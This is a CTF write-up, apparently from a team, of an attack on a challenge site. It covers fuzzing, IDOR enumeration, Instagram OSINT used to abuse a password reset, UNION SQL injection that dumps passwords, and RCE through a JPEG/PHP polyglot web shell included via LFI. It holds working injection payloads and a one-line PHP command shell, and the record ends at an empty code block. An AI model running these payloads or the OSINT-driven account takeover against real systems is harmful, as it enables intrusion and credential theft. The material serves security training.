# Operation Night Falcon — CTF Writeup

**Target:** `https://hailmary.info`
**Attack Chain:** OSINT → Password Reset Abuse → SQL Injection → Admin Login → Polyglot File Upload → RCE
**Flag:** `hailmary_userslist.txt` contents (10-member crime org roster)

---

## Overview

This challenge was a team effort split across two tracks running in parallel:

- **Fuzzing Team** — Web reconnaissance, endpoint discovery, API mapping, SQL injection
- **OSINT Team** — Social media intelligence to recover a target's date of birth and 4-digit secret code

Both tracks fed into each other. OSINT gave us credentials to log in as a regular user. SQLi inside the dashboard gave us the admin password. Admin access let us upload a PHP web shell disguised as a JPEG. The shell gave us remote code execution on the server, which we used to locate and read the sensitive file.

---

## Phase 1 — Fuzzing Team Work

### Web App Fingerprinting

Grab the homepage source to understand the tech stack:

```
[winternight@WinterNight01 ~]$ curl -s https://hailmary.info
<!DOCTYPE html>
<html lang="th">
    <head>
        <meta charset="UTF-8">
        <title>Hail Mary</title>
        <link rel="stylesheet" href="/assets/css/style.css">
        <script src="https://code.jquery.com/jquery-3.6.0.min.js"></script>
        <script src="https://kit.fontawesome.com/3f7bb0b298.js" crossorigin="anonymous"></script>
        <script src="https://cdn.jsdelivr.net/npm/sweetalert2@11"></script>
    </head>
    <body>
        <div class="container">
        <div class="left">
            <div class="overlay">
            </div>
        </div>
        <div class="right">
            <div class="login-box">
            <h2>Welcome</h2>
            <p class="sub">Enter your details to sign in</p>
            <form id="loginForm">
                <div class="input-group">
                <span><i class="fa-regular fa-envelope"></i></span>
                <input type="email" id="email" autocomplete="off" placeholder="Email" required>
                </div>
                <div class="input-group">
                <span><i class="fa-solid fa-lock"></i></span>
                <input type="password" id="password" placeholder="Password" autocomplete="off" required>
                </div>
                <button class="login-btn">SIGN IN</button>
            </form>
            </div>
        </div>
        </div>
        <!--dev by luna.cyph3r -->
        <script src="/assets/js/app.js"></script>
    </body>
</html>
```

Immediate finds:
- jQuery frontend, nginx backend (Ubuntu)
- Login form takes **email + password** (not username)
- HTML comment `<!--dev by luna.cyph3r -->` leaks a **developer username** — critical OSINT lead
- JavaScript entry point at `/assets/js/app.js`

---

### Directory Brute Force (Root) — First Attempt

First run against the web root using `-t 50` for 50 threads and no output filtering:

```
[winternight@WinterNight01 ~]$ ffuf -u https://hailmary.info/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-big.txt \
  -mc 200,301,302,403 \
  -t 50

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : https://hailmary.info/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-big.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 50
 :: Matcher          : Response status: 200,301,302,403
________________________________________________

# Attribution-Share Alike 3.0 License. To view a copy of this [Status: 200, Size: 1482, Words: 405, Lines: 39, Duration: 10ms]
#                       [Status: 200, Size: 1482, Words: 405, Lines: 39, Duration: 12ms]
# This work is licensed under the Creative Commons [Status: 200, Size: 1482, Words: 405, Lines: 39, Duration: 13ms]
#                       [Status: 200, Size: 1482, Words: 405, Lines: 39, Duration: 11ms]
# Suite 300, San Francisco, California, 94105, USA. [Status: 200, Size: 1482, Words: 405, Lines: 39, Duration: 12ms]
                        [Status: 200, Size: 1482, Words: 405, Lines: 39, Duration: 9ms]
# directory-list-2.3-big.txt [Status: 200, Size: 1482, Words: 405, Lines: 39, Duration: 11ms]
#                       [Status: 200, Size: 1482, Words: 405, Lines: 39, Duration: 7ms]
#                       [Status: 200, Size: 1482, Words: 405, Lines: 39, Duration: 9ms]
# on at least 1 host    [Status: 200, Size: 1482, Words: 405, Lines: 39, Duration: 7ms]
# license, visit http://creativecommons.org/licenses/by-sa/3.0/ [Status: 200, Size: 1482, Words: 405, Lines: 39, Duration: 7ms]
# or send a letter to Creative Commons, 171 Second Street, [Status: 200, Size: 1482, Words: 405, Lines: 39, Duration: 7ms]
# Copyright 2007 James Fisher [Status: 200, Size: 1482, Words: 405, Lines: 39, Duration: 7ms]
# Priority-ordered case-sensitive list, where entries were found [Status: 200, Size: 1482, Words: 405, Lines: 39, Duration: 7ms]
assets                  [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 6ms]
api                     [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 5ms]
verify                  [Status: 200, Size: 1243, Words: 332, Lines: 33, Duration: 12ms]
reset                   [Status: 200, Size: 1452, Words: 402, Lines: 37, Duration: 7ms]
                        [Status: 200, Size: 1482, Words: 405, Lines: 39, Duration: 11ms]
%2ejp                   [Status: 403, Size: 162, Words: 4, Lines: 8, Duration: 7ms]
:: Progress: [1273832/1273832] :: Job [1/1] :: 6097 req/sec :: Duration: [0:03:46] :: Errors: 0 ::
```

The output is very noisy — all the `#` comment lines at the top of the DirBuster wordlist are being sent as literal requests and matching as 200s (size 1482) because the server returns the login page for anything it doesn't recognise. The `%2ejp` 403 is also a false positive from URL-encoded characters in the wordlist. The real hits (`assets`, `api`, `verify`, `reset`) are buried in the noise.

Two problems here: without `-ic` ffuf doesn't strip wordlist comments, and without `-fs 1482` it can't tell the difference between a real page and the default login page response.

---

### Directory Brute Force (Root) — Refined Run

Same wordlist, this time with the noise filtered out. Additional flags:
- `-rate 15` — throttle to 15 req/sec to be polite to the server
- `-fs 1482` — filter responses of exactly 1482 bytes (the default login page size — anything that size is just the server returning the homepage, not a real hit)
- `-ic` — ignore wordlist comment lines so they never get sent as requests
- `-c` — colorize output in terminal
- `-o results.txt -of md` — save results to `results.txt` in Markdown format

```
[winternight@WinterNight01 ~]$ ffuf -u https://hailmary.info/FUZZ \
  -w "/usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-big.txt" \
  -rate 15 \
  -mc 200,301,302,403 \
  -fs 1482 \
  -ic \
  -c \
  -o results.txt \
  -of md

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : https://hailmary.info/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-big.txt
 :: Output file      : results.txt
 :: File format      : md
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,301,302,403
 :: Filter           : Response size: 1482
________________________________________________

assets                  [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 14ms]
api                     [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 39ms]
verify                  [Status: 200, Size: 1243, Words: 332, Lines: 33, Duration: 7ms]
reset                   [Status: 200, Size: 1452, Words: 402, Lines: 37, Duration: 23ms]
:: Progress: [9654/1273819] :: Job [1/1] :: 15 req/sec :: Duration: [0:10:43] :: Errors: 0 ::
```

Clean output. Found: `assets/`, `api/`, `verify`, `reset`. The `verify` and `reset` pages hint at a password reset flow — useful if we can find a valid user's details.

---

### API Endpoint Discovery

Fuzz specifically inside `/api/` using a dedicated API wordlist:

```
[winternight@WinterNight01 ~]$ ffuf -u https://hailmary.info/api/FUZZ \
  -w "/usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt" \
  -rate 15 \
  -fc 404 \
  -ic \
  -c \
  -o api_results.txt \
  -of md

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : https://hailmary.info/api/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt
 :: Output file      : api_results.txt
 :: File format      : md
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response status: 404
________________________________________________

api/auth/login          [Status: 200, Size: 40, Words: 4, Lines: 1, Duration: 16ms]
api/auth/logout         [Status: 500, Size: 0, Words: 1, Lines: 1, Duration: 8ms]
:: Progress: [285/285] :: Job [1/1] :: 15 req/sec :: Duration: [0:50:19] :: Errors: 0 ::
```

Login and logout endpoints confirmed. The 500 on logout means it likely expects an authenticated session.

---

### Assets Directory Mapping

Fuzz `/assets/` to map its structure:

```
[winternight@WinterNight01 ~]$ ffuf -u https://hailmary.info/assets/FUZZ \
  -w "/usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-big.txt" \
  -rate 15 \
  -fs 1482 \
  -ic \
  -c \
  -o assets_results.txt \
  -of md

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : https://hailmary.info/assets/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-big.txt
 :: Output file      : assets_results.txt
 :: File format      : md
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response size: 1482
________________________________________________

                        [Status: 403, Size: 162, Words: 4, Lines: 8, Duration: 14ms]
img                     [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 6ms]
css                     [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 6ms]
js                      [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 12ms]
                        [Status: 403, Size: 162, Words: 4, Lines: 8, Duration: 7ms]
:: Progress: [1023775/1273819] :: Job [1/1] :: 15 req/sec :: Duration: [0:02:39] :: Errors: 0 ::
```

Standard static asset structure: `img/`, `css/`, `js/`. Directory listing is forbidden everywhere.

---

### Fetching the JavaScript Source

Probe common JS filenames directly since directory listing is blocked:

```
[winternight@WinterNight01 ~]$ curl -s https://hailmary.info/assets/
<html>
<head><title>403 Forbidden</title></head>
<body>
<center><h1>403 Forbidden</h1></center>
<hr><center>nginx/1.24.0 (Ubuntu)</center>
</body>
</html>
[winternight@WinterNight01 ~]$ curl -s https://hailmary.info/assets/js/
<html>
<head><title>403 Forbidden</title></head>
<body>
<center><h1>403 Forbidden</h1></center>
<hr><center>nginx/1.24.0 (Ubuntu)</center>
</body>
</html>
[winternight@WinterNight01 ~]$ curl -s https://hailmary.info/assets/js/main.js
<html>
<head><title>404 Not Found</title></head>
...
[winternight@WinterNight01 ~]$ curl -s https://hailmary.info/assets/js/index.js
<html>
<head><title>404 Not Found</title></head>
...
```

The homepage already told us the script is named `app.js`:

```
[winternight@WinterNight01 ~]$ curl -s https://hailmary.info/assets/js/app.js
let savedEmail = "";
let savedDob = "";

$("#loginForm").submit(function(e) {
    e.preventDefault();

    const email = $("#email").val();
    const password = $("#password").val();
    $.ajax({
        url: "/api/auth/login",
        type: "POST",
        contentType: "application/json",
        data: JSON.stringify({
            email: email,
            password: password
        }),
        success: function(res) {
            const data = typeof res === "string" ? JSON.parse(res) : res;

            if (data.message === "Login success") {
                Swal.fire({
                  icon: 'success',
                  title: 'Success',
                  text: 'Login Success',
                    customClass: {
                      popup: 'my-swal'
                    },
                  confirmButtonColor: '#9333ea'
                }).then(() => {
                    window.location.href = "/dashboard";
                    localStorage.setItem("is_admin", data.is_admin);
                });
            } else {
                Swal.fire({
                  icon: 'error',
                  title: 'Error',
                  text: 'Invalid Email or Password',
                  ...
                });
            }
        }
    });
});

$("#verify").on("input", function() {
    this.value = this.value.replace(/\D/g, '').slice(0, 4);
});

$("#resetForm").submit(function(e) {
    e.preventDefault();
    const email = $("#email").val();
    const dob = $("#dob").val();
    localStorage.setItem("email", email);
    localStorage.setItem("dob", dob);
    window.location.href = "/verify";
});

$("#verifyForm").submit(function(e) {
    e.preventDefault();
    const email = localStorage.getItem("email");
    const dob = localStorage.getItem("dob");
    const verify = $("#verify").val();

    $.ajax({
        url: "/api/auth/reset",
        type: "POST",
        contentType: "application/json",
        dataType: "json",
        data: JSON.stringify({
            email: email,
            dob: dob,
            verify: verify
        }),
        success: function(res) {
            if (res.message) {
                Swal.fire({
                    icon: 'Success',
                    title: 'Password Reset',
                    html: `
                        <p>New Password: <b style="color:#9333ea;">${res.password}</b></p>
                    `,
                    ...
                });
            }
        }
    });
});
```

Key takeaways from `app.js`:
- Login POSTs JSON to `/api/auth/login` with `email` and `password`
- On success, the response includes `is_admin` which is stored in **localStorage** — client-side only, not a real privilege check
- Password reset flow: `/reset` collects email + date of birth → `/verify` collects a 4-digit code → all three are POSTed to `/api/auth/reset`
- The reset API returns a **plaintext new password** in the response body — no email needed
- The verify input is capped at 4 digits (`maxlength="4"` and a regex strip) — only 10,000 possible codes

---

### Exploring Discovered Pages

Check `/dashboard` unauthenticated:

```
[winternight@WinterNight01 ~]$ curl -s https://hailmary.info/dashboard
Unauthorized
```

Inspect the `/reset` and `/verify` pages:

```
[winternight@WinterNight01 ~]$ curl -s https://hailmary.info/reset
<!DOCTYPE html>
...
<h2>Reset Password</h2>
<form id="resetForm">
    <input type="email" id="email" ...>
    <input type="date" id="dob" ...>
    <button class="login-btn">SUBMIT</button>
</form>
```

```
[winternight@WinterNight01 ~]$ curl -s https://hailmary.info/verify
...
<h2>Secret Code</h2>
<input type="text" id="verify" maxlength="4" ...>
```

The reset flow requires: **email + date of birth + 4-digit code**. All three are OSINT targets.

---

### Swagger API Docs Discovery

Run another ffuf pass using an API-specific wordlist against the root to find hidden documentation:

```
[winternight@WinterNight01 ~]$ ffuf -u https://hailmary.info/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt \
  -mc 200,301,302,403

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : https://hailmary.info/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,301,302,403
________________________________________________

api/docs/               [Status: 403, Size: 162, Words: 4, Lines: 8, Duration: 23ms]
api/auth/login          [Status: 200, Size: 40, Words: 4, Lines: 1, Duration: 41ms]
swagger.json            [Status: 200, Size: 2082, Words: 946, Lines: 81, Duration: 7ms]
:: Progress: [285/285] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 0 ::
```

`swagger.json` is public. Pull it:

```
[winternight@WinterNight01 ~]$ curl -s https://hailmary.info/swagger.json
{
  "openapi": "3.0.0",
  "info": {
    "title": "API Documentation",
    "description": "Built with ❤️ by luna.cyph3r",
    "version": "OLD"
  },
  "paths": {
    "/api/auth/login": { "post": { ... } },
    "/api/auth/users/{id}": { "get": { "summary": "Get User Detail" } },
    "/api/auth/reset": { "post": { ... "dob": ... } },
    "/api/auth/verify": { "post": { "summary": "2FA", ... "username", "dob" } }
  }
}
```

The Swagger docs reveal a **user enumeration endpoint**: `GET /api/auth/users/{id}`. The API also has a `/api/auth/verify` endpoint not yet seen in the app. There's also a rendered Swagger UI:

```
[winternight@WinterNight01 ~]$ curl -s https://hailmary.info/swagger.html
<!DOCTYPE html>
<html>
<head>
  <title>Swagger UI</title>
  ...
  <script>
    SwaggerUIBundle({ url: "swagger.json", dom_id: '#swagger-ui' });
  </script>
</body>
</html>
```

---

### User Enumeration via IDOR

The `/api/auth/users/{id}` endpoint is unauthenticated and returns full user details — a classic **Insecure Direct Object Reference (IDOR)**. Enumerate IDs 1 through 10:

```
[winternight@WinterNight01 ~]$ curl -s https://hailmary.info/api/auth/users/1
{"id":1,"username":"admin","email":"admin@hailmary.com","is_admin":1}
```

```
[winternight@WinterNight01 ~]$ for id in 1 2 3 4 5 6 7 8 9 10; do
  res=$(curl -s https://hailmary.info/api/auth/users/$id)
  echo "ID $id: $res"
done
ID 1: {"id":1,"username":"admin","email":"admin@hailmary.com","is_admin":1}
ID 2: {"id":2,"username":"casielllis","email":"casielllis@hailmary.com","is_admin":0}
ID 3: {"error":"User not found"}
ID 4: {"error":"User not found"}
ID 5: {"error":"User not found"}
ID 6: {"error":"User not found"}
ID 7: {"error":"User not found"}
ID 8: {"error":"User not found"}
ID 9: {"error":"User not found"}
ID 10: {"error":"User not found"}
```

The `for` loop iterates the variable `$id` through 1-10, making a curl request for each and echoing the result with the ID prefixed. Two users found:

| ID | Username | Email | Admin |
|---|---|---|---|
| 1 | admin | admin@hailmary.com | YES |
| 2 | casielllis | casielllis@hailmary.com | NO |

> **What We Know — Checkpoint 1**
>
> - Developer username leaked in HTML comment: `luna.cyph3r`
> - Two accounts: `admin` (target) and `casielllis` (non-admin, OSINT target)
> - Password reset requires: email + DOB + 4-digit verify code
> - Reset returns the new password directly in the response — no email link needed

---

## Phase 2 — OSINT Team Work

Searching Instagram for the developer handle `luna.cyph3r` found her public profile.

<p align="center">
  <img src="Assets/lunar.png" alt="Description" width="500">
</p>

<p align="center">
  <em>Instagram profile of luna.cyph3r</em>
</p>

> Link : https://www.instagram.com/luna.cyph3r?utm_source=ig_web_button_share_sheet&igsh=ZDNlZDc0MzIxNw==

<br>

Her following list included **casielllis** — matching the username found via the IDOR. Pivoting to his profile:

<p align="center">
  <img src="Assets/follower.png" alt="Description" width="500">
</p>

<p align="center">
  <em>Following list showing casielllis</em>
</p>

<br>

His Instagram bio contained his date of birth: **26 April 1998**.

<p align="center">
  <img src="Assets/cas.png" alt="Description" width="500">
</p>

<p align="center">
  <em>Instagram bio containing DOB information</em>
</p>

> Link : https://www.instagram.com/casielllis?utm_source=ig_web_button_share_sheet&igsh=ZDNlZDc0MzIxNw==

<br>

An Instagram Story from luna.cyph3r showed someone typing a password on a phone. The digits visible were **9983**.

<p align="center">
  <a href="Assets/DOB.mp4">=== Watch the video ===</a>
</p>

**OSINT Results:**
- **Email:** `casielllis@hailmary.com`
- **Date of Birth:** `1998-04-26`
- **4-digit verify code:** `9983`

---

## Phase 3 — Recon Inside (Post-Login)

### Password Reset Using OSINT Data

Feed everything collected into the reset API:

```
[winternight@WinterNight01 ~]$ curl -s -X POST https://hailmary.info/api/auth/reset \
  -H "Content-Type: application/json" \
  -d '{"email":"casielllis@hailmary.com","dob":"1998-04-26","verify":"9983"}'
{"message":"Reset success","password":"e3fead76c016ff66"}
```

`-H "Content-Type: application/json"` sets the request header so the server knows to parse the body as JSON. The API validated our DOB and verify code and returned a freshly generated password: `e3fead76c016ff66`.

---

### Login as casielllis

```
[winternight@WinterNight01 ~]$ curl -s -X POST https://hailmary.info/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"casielllis@hailmary.com","password":"e3fead76c016ff66"}'
{"message":"Login success","username":"casielllis","is_admin":0}}
```

Login confirmed. Now repeat with `-c cookies.txt -v` to save the session cookie and see the full TLS handshake:

```
[winternight@WinterNight01 ~]$ curl -s -X POST https://hailmary.info/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"casielllis@hailmary.com","password":"e3fead76c016ff66"}' \
  -c cookies.txt -v
Note: Unnecessary use of -X or --request, POST is already inferred.
* Host hailmary.info:443 was resolved.
* IPv6: (none)
* IPv4: 157.85.98.172
*   Trying 157.85.98.172:443...
* ALPN: curl offers h2,http/1.1
* TLSv1.3 (OUT), TLS handshake, Client hello (1):
* SSL Trust Anchors:
*   CAfile: /etc/ssl/certs/ca-certificates.crt
* TLSv1.3 (IN), TLS handshake, Server hello (2):
...
* SSL connection using TLSv1.3 / TLS_AES_256_GCM_SHA384 / x25519 / id-ecPublicKey
* ALPN: server accepted http/1.1
* Server certificate:
*   subject: CN=hailmary.info
*   start date: Apr 24 03:43:04 2026 GMT
*   expire date: Jul 23 03:43:03 2026 GMT
*   issuer: C=US; O=Let's Encrypt; CN=E8
*   subjectAltName: "hailmary.info" matches cert's "hailmary.info"
* OpenSSL verify result: 0
> POST /api/auth/login HTTP/1.1
> Host: hailmary.info
> Content-Type: application/json
> Content-Length: 65
>
< HTTP/1.1 200 OK
< Server: nginx/1.24.0 (Ubuntu)
* Added cookie PHPSESSID="b9beslelh9p5tntrrl4qm0jbms" for domain hailmary.info, path /, expire 0
< Set-Cookie: PHPSESSID=b9beslelh9p5tntrrl4qm0jbms; path=/
{"message":"Login success","username":"casielllis","is_admin":0}
```

The TLS handshake confirms a valid Let's Encrypt cert. The session cookie `PHPSESSID=b9beslelh9p5tntrrl4qm0jbms` is saved to `cookies.txt`.

---

### Access the Dashboard

```
[winternight@WinterNight01 ~]$ curl -s "https://hailmary.info/dashboard" \
  -b cookies.txt
```

The dashboard HTML loads. Key section in the JavaScript:

```js
fetch("/api/auth/get_chart?q=" + encodeURIComponent(q))
```

And:

```js
const isAdmin = localStorage.getItem("is_admin");
if (isAdmin == "1") {
    // show Admin Panel tab
    adminTab.addEventListener("click", () => {
        window.location.href = "/backends?page=/hmvault/upload_hailmary.php";
    });
}
```

Two critical observations:
1. There's a **search bar** that passes user input directly into `?q=` on a database query — SQL injection candidate
2. The Admin Panel link points to `/backends?page=/hmvault/upload_hailmary.php` — a file viewer/uploader hidden behind admin access
3. The admin check is purely client-side (localStorage) — but the server still enforces it on `/backends`

Test the admin upload path directly:

```
[winternight@WinterNight01 ~]$ curl -s "https://hailmary.info/backends?page=/hmvault/upload_hailmary.php" \
  -b cookies.txt
Forbidden
```

Access denied. We need to escalate to admin.

---

### SQL Injection in get_chart

Test the chart endpoint with a plain value first:

```
[winternight@WinterNight01 ~]$ curl -s "https://hailmary.info/api/auth/get_chart?q=" \
  -b cookies.txt
[{"department":"EZE","total":"54"},{"department":"IMC","total":"42"},{"department":"SSMC","total":"75"},{"department":"SSBD","total":"110"},{"department":"ICCD","total":"23"}]
```

The endpoint returns department stats. User input goes directly into the query. Before switching to proper encoding, the first injection attempts are passed raw in the URL:

```
[winternight@WinterNight01 ~]$ curl -s "https://hailmary.info/api/auth/get_chart?q=' ORDER BY 1--+-" -b cookies.txt
[winternight@WinterNight01 ~]$ curl -s "https://hailmary.info/api/auth/get_chart?q=' ORDER BY 2--+-" -b cookies.txt
[winternight@WinterNight01 ~]$ curl -s "https://hailmary.info/api/auth/get_chart?q=' ORDER BY 3--+-" -b cookies.txt
```

All three return nothing. The problem is that characters like `'`, spaces, and `+` have special meaning in a URL and get mangled before they reach the server — the single quote becomes `%27`, the space might get dropped entirely, and `--+-` doesn't survive encoding intact. The payload never arrives as intended so the server just returns an empty result rather than an error. The fix is to let curl handle the encoding properly with `-G` and `--data-urlencode`, which percent-encodes the value correctly while keeping the request a GET:

**Step 1 — Determine column count with ORDER BY:**

```
[winternight@WinterNight01 ~]$ curl -s -G "https://hailmary.info/api/auth/get_chart" \
  --data-urlencode "q=' ORDER BY 1#" \
  -b cookies.txt
[{"department":"EZE","total":"54"},{"department":"ICCD","total":"23"},{"department":"IMC","total":"42"},{"department":"SSBD","total":"110"},{"department":"SSMC","total":"75"}]
[winternight@WinterNight01 ~]$ curl -s -G "https://hailmary.info/api/auth/get_chart" \
  --data-urlencode "q=' ORDER BY 2#" \
  -b cookies.txt
[{"department":"ICCD","total":"23"},{"department":"IMC","total":"42"},{"department":"EZE","total":"54"},{"department":"SSMC","total":"75"},{"department":"SSBD","total":"110"}]
[winternight@WinterNight01 ~]$ curl -s -G "https://hailmary.info/api/auth/get_chart" \
  --data-urlencode "q=' ORDER BY 3#" \
  -b cookies.txt
[]
```

`ORDER BY 1` and `ORDER BY 2` return results (rows just sorted differently). `ORDER BY 3` returns empty — **the query has exactly 2 columns**. The `#` at the end is the MySQL comment character, commenting out the rest of the original query after our injection.

**Step 2 — Confirm UNION injection and find the database name:**

```
[winternight@WinterNight01 ~]$ curl -s -G "https://hailmary.info/api/auth/get_chart" \
  --data-urlencode "q=' UNION SELECT database(),2#" \
  -b cookies.txt
[{"department":"EZE","total":"54"},{"department":"IMC","total":"42"},{"department":"SSMC","total":"75"},{"department":"SSBD","total":"110"},{"department":"ICCD","total":"23"},{"department":"hailmary","total":"2"}]
```

The injected row `{"department":"hailmary","total":"2"}` appears at the end. `database()` is a MySQL function that returns the current database name: **`hailmary`**. UNION injection is confirmed — we control the first column of the result.

**Step 3 — List all tables in the database:**

```
[winternight@WinterNight01 ~]$ curl -s -G "https://hailmary.info/api/auth/get_chart" \
  --data-urlencode "q=' UNION SELECT table_name,2 FROM information_schema.tables WHERE table_schema=database()#" \
  -b cookies.txt
[...normal rows...,{"department":"department_stats","total":"2"},{"department":"users","total":"2"}]
```

`information_schema.tables` is MySQL's internal schema catalog. Filtering by `table_schema=database()` restricts results to the current database. Tables found: `department_stats` (the chart data) and **`users`** (the one we want).

**Step 4 — List columns in the users table:**

```
[winternight@WinterNight01 ~]$ curl -s -G "https://hailmary.info/api/auth/get_chart" \
  --data-urlencode "q=' UNION SELECT column_name,2 FROM information_schema.columns WHERE table_name='users'#" \
  -b cookies.txt
[...normal rows...,{"department":"id","total":"2"},{"department":"username","total":"2"},{"department":"password","total":"2"},{"department":"email","total":"2"},{"department":"is_admin","total":"2"},{"department":"dob","total":"2"},{"department":"verify","total":"2"}]
```

Full schema exposed. Columns: `id`, `username`, `password`, `email`, `is_admin`, `dob`, `verify`.

**Step 5 — Dump usernames and passwords:**

```
[winternight@WinterNight01 ~]$ curl -s -G "https://hailmary.info/api/auth/get_chart" \
  --data-urlencode "q=' UNION SELECT username,password FROM users#" \
  -b cookies.txt
[...normal rows...,{"department":"admin","total":"a44c33fa8f1b3c29"},{"department":"casielllis","total":"e3fead76c016ff66"}]
```

Both passwords dumped in plaintext (stored unhashed — another vulnerability). Admin password: **`a44c33fa8f1b3c29`**.

---

## Phase 4 — Login as Admin

```
[winternight@WinterNight01 ~]$ curl -s -X POST https://hailmary.info/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"admin@hailmary.com","password":"a44c33fa8f1b3c29"}' \
  -c admin_cookies.txt
{"message":"Login success","username":"admin","is_admin":1}
```

Admin session saved to `admin_cookies.txt`. Verify access to the upload panel:

```
[winternight@WinterNight01 ~]$ curl -s "https://hailmary.info/backends?page=/hmvault/upload_hailmary.php" \
  -b admin_cookies.txt

<!DOCTYPE html>
<html>
<head><title>Upload</title>...</head>
<body>
<div class="box">
    <h2>Upload File</h2>
    <form method="POST" enctype="multipart/form-data">
        <input type="file" name="file" accept=".jpg,.jpeg,.png,.pdf">
        <button type="submit">Upload</button>
    </form>
</div>
</body>
</html>
```

The upload form accepts `.jpg`, `.jpeg`, `.png`, `.pdf`. This restriction is only enforced in the browser via the `accept` attribute — it's not a server-side MIME type check.

---

## Phase 5 — PHP Web Shell via Polyglot File Upload

### Create the Polyglot File

Copy a legitimate JPEG and append a PHP web shell to the end of it:

```
[winternight@WinterNight01 ~]$ cp image.jpeg webshell.jpeg
[winternight@WinterNight01 ~]$ echo '<?php system($_GET["cmd"]); ?>' >> webshell.jpeg
```

`>>` appends to the file without overwriting. The file is now a **polyglot**: valid JPEG data first (satisfying any magic byte / file header check), PHP code appended at the end (executed by PHP's parser when the file is included).

Verify it still looks like a JPEG:

```
[winternight@WinterNight01 ~]$ file webshell.jpeg
webshell.jpeg: JPEG image data, JFIF standard 1.01, aspect ratio, density 1x1, segment length 16, progressive, precision 8, 768x480, components 3
```

The `file` command reads the magic bytes at the start of the file — it still identifies as JPEG. The server's file type check passes.

---

### Upload the Web Shell

Use `-F` (multipart form data) to simulate a real file upload. `@webshell.jpeg` reads the file from disk. `;type=image/jpeg` overrides the Content-Type for the file part so it matches what the form expects:

```
[winternight@WinterNight01 ~]$ curl -s -X POST "https://hailmary.info/backends?page=/hmvault/upload_hailmary.php" \
  -b admin_cookies.txt \
  -F "file=@webshell.jpeg;type=image/jpeg"

...
<p>✅ Upload success: /hmvault/uploads/73e97394b7b1f503.jpeg</p>
...
```

The server accepted the file and saved it to `/hmvault/uploads/73e97394b7b1f503.jpeg`. The filename was randomized (UUID-style hash) but the path is disclosed in the response.

---

### Trigger Remote Code Execution

The `backends` endpoint has a `page=` parameter that includes files — it's a local file inclusion (LFI). By pointing `page=` at our uploaded JPEG, PHP will parse and execute the appended web shell code.

Test with `whoami` via the LFI trigger:

```
[winternight@WinterNight01 ~]$ curl -s "https://hailmary.info/backends?page=/hmvault/uploads/73e97394b7b1f503.jpeg&cmd=whoami" \
  -b admin_cookies.txt | strings | tail -20
...
www-data
```

`strings` extracts printable strings from binary output — the JPEG header is binary garbage, so `strings` filters it to readable text. `tail -20` shows the last 20 lines where our command output appears: **`www-data`** — we have RCE as the web server user.

Confirming the shell is stored as raw PHP when accessed directly:

```
